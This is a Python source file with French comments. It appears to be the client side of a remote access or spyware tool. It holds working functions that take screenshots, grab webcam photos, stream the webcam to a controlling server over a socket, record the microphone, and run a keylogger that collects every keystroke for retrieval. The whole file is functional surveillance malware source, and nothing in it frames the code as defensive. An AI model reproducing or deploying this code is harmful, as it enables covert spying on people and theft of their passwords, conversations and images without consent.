import mss
import io
import cv2
import wave
import socket
import sounddevice as sd
from PIL import Image
from common.protocol import recv_message,send_message,TYPE_ERROR,TYPE_IMAGE,TYPE_TEXT,FORMAT
from pynput import keyboard

def take_screenshot() -> bytes:
    """Prend une capture d'écran (écran principal) et la retourne en JPEG (bytes)."""
    with mss.mss() as sct:
        monitor = sct.monitors[1]
        raw = sct.grab(monitor)
        img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")

    buffer = io.BytesIO()
    img.save(buffer, format="JPEG", quality=75)
    return buffer.getvalue()


def webcam_snapshot() -> bytes:
    """Prend une photo avec la webcam par défaut et la retourne en JPEG (bytes)."""
    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        raise RuntimeError("Impossible d'ouvrir la webcam.")

    try:
        ret, frame = cap.read()
        if not ret:
            raise RuntimeError("Impossible de capturer une image depuis la webcam.")

        ok, encoded = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 75])
        if not ok:
            raise RuntimeError("Erreur lors de l'encodage JPEG.")
        return encoded.tobytes()
    finally:
        cap.release()

def webcam_stream(connection: socket.socket) -> None:
    """Diffuse la webcam frame par frame jusqu'à recevoir 'stop' du serveur."""
    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        send_message(connection, TYPE_ERROR, "Impossible d'ouvrir la webcam.".encode(FORMAT))
        return

    try:
        while True:
            ret, frame = cap.read()
            if not ret:
                send_message(connection, TYPE_ERROR, "Erreur lecture webcam.".encode(FORMAT))
                break

            ok, encoded = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 60])
            if not ok:
                continue

            # Envoie la frame puis attend l'ordre du serveur ("next" ou "stop")
            send_message(connection, TYPE_IMAGE, encoded.tobytes())
            msg_type, data = recv_message(connection)
            if msg_type == TYPE_TEXT and data.decode(FORMAT) == "stop":
                break
    finally:
        cap.release()


def record_audio(seconds: int, sample_rate: int = 44100) -> bytes:
    """Enregistre le microphone pendant `seconds` secondes et retourne un fichier WAV en bytes."""
    recording = sd.rec(
        int(seconds * sample_rate),
        samplerate=sample_rate,
        channels=1,
        dtype="int16",
    )
    sd.wait()
    buffer = io.BytesIO()
    with wave.open(buffer, "wb") as wf:
        wf.setnchannels(1)
        wf.setsampwidth(2)
        wf.setframerate(sample_rate)
        wf.writeframes(recording.tobytes())
    return buffer.getvalue()

 #fonction keylogger
touches: list[str] = []
listener = None

def enregistrer_touche(key) -> None:
    """Ajoute chaque touche pressée dans la liste."""
    try:
        if key.char is not None:
            touches.append(key.char)
    except AttributeError:
        if key == keyboard.Key.space:
            touches.append(" ")
        elif key == keyboard.Key.enter:
            touches.append("\n")
        else:
            touches.append(f"[{key.name}]")

def start_keylogger() -> str:
    """Démarre le keylogger."""
    global listener
    if listener is not None:
        return "Le keylogger est déjà actif."
    listener = keyboard.Listener(on_press=enregistrer_touche)
    listener.start()
    return "Keylogger démarré."


def stop_keylogger() -> str:
    """Arrête le keylogger."""
    global listener
    if listener is None:
        return "Le keylogger n'est pas actif."
    listener.stop()
    listener = None
    return "Keylogger arrêté."


def get_keylogs() -> str:
    """Récupère les touches enregistrées et vide la liste."""
    if not touches:
        return "Aucune frappe enregistrée."
    contenu = "".join(touches)
    touches.clear()
    return contenu
